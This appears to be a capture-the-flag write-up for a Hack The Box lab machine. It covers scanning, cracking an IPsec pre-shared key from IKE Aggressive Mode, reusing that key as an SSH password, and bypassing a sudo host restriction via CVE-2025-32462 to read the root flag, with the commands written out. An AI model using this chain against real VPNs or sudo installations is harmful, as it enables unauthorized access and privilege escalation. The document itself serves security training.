---
layout: post
title:  "Expressway"
date:   2026-12-31 15:23:07 -0500
categories: HTB-machine linux easy
tags: HTB CTF writeup nmap ike-scan ipsec psk-crack sudo cve-2025-32462
---

{% raw %}
## Recon

First I scan all TCP ports, then the top 100 UDP ports.

```bash
nmap -Pn -p- --min-rate 3000 -T4 10.129.102.11
nmap -sU --top-ports 100 10.129.102.11
```

There are only two interesting ports:

```text
22/tcp   SSH      OpenSSH 10.0p2 Debian
500/udp  ISAKMP   IPsec VPN (IKE)
```

SSH alone does not give us much without credentials, so I look at the VPN on UDP 500.

## Foothold

I start with a normal (Main Mode) `ike-scan` to confirm the VPN config.

```bash
ike-scan 10.129.102.11
```

It uses `3DES/SHA1/modp1024` with a PSK (pre-shared key) and XAUTH.

Next I try Aggressive Mode. This mode is weaker because the server sends back its identity and a hash of the PSK, which we can crack offline.

```bash
ike-scan --aggressive --id=vpn 10.129.102.11
```

We get the identity `ike@expressway.htb` and the PSK hash. I saved the hash to `psk_hash.txt` and cracked it with `psk-crack` and rockyou.

```bash
psk-crack -d /usr/share/wordlists/rockyou.txt psk_hash.txt
```

The PSK is `freakingrockstarontheroad`.

## User

The identity was `ike@expressway.htb`, so `ike` looks like a username. I tried the PSK as the SSH password and it worked, because the same password is reused for both.

```bash
ssh ike@10.129.102.11   # password: freakingrockstarontheroad
cat ~/user.txt
```

## Root

I check my sudo rights and the sudo version.

```bash
sudo -l
/usr/local/bin/sudo --version
```

On the hostname `expressway`, `ike` has no sudo privileges. But the version is 1.9.17, which is affected by CVE-2025-32462.

The Squid proxy log at `/var/log/squid/access.log.1` shows another hostname: `offramp.expressway.htb`. This matters because the sudoers rule is tied to that host:

```text
ike offramp.expressway.htb = (root) NOPASSWD: ALL
```

So `ike` can run anything as root without a password, but only on `offramp`. The bug is that this sudo version trusts the hostname we give with the `-h` flag and does not verify it. We can just say we are `offramp.expressway.htb` and bypass the host restriction.

```bash
/usr/local/bin/sudo -h offramp.expressway.htb cat /root/root.txt
```

This runs as root, and we get the root flag.
{% endraw %}
